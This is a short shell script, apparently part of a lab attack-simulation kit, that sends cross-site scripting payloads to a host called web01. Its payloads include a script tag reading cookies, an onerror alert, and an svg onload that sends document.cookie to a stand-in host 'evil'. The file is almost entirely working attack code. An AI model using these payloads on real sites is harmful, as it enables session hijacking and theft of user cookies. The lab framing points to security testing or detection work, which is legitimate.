#!/bin/sh
# Cross-site scripting against web01: reflected and stored payloads (T1190).
STEP_TOTAL=1; . /lab/attacks/lib.sh
use_ip
step "Injecting script payloads into web01"
for p in "/search.php?q=%3Cscript%3Edocument.cookie%3C/script%3E" \
         "/search.php?q=%3Cimg%20src=x%20onerror=alert(1)%3E" \
         "/comment.php?body=%3Csvg%20onload=fetch('//evil/'%2Bdocument.cookie)%3E"; do
    hit "$p"; nap
done
say "XSS payloads sent"
done_attack "xss finished"
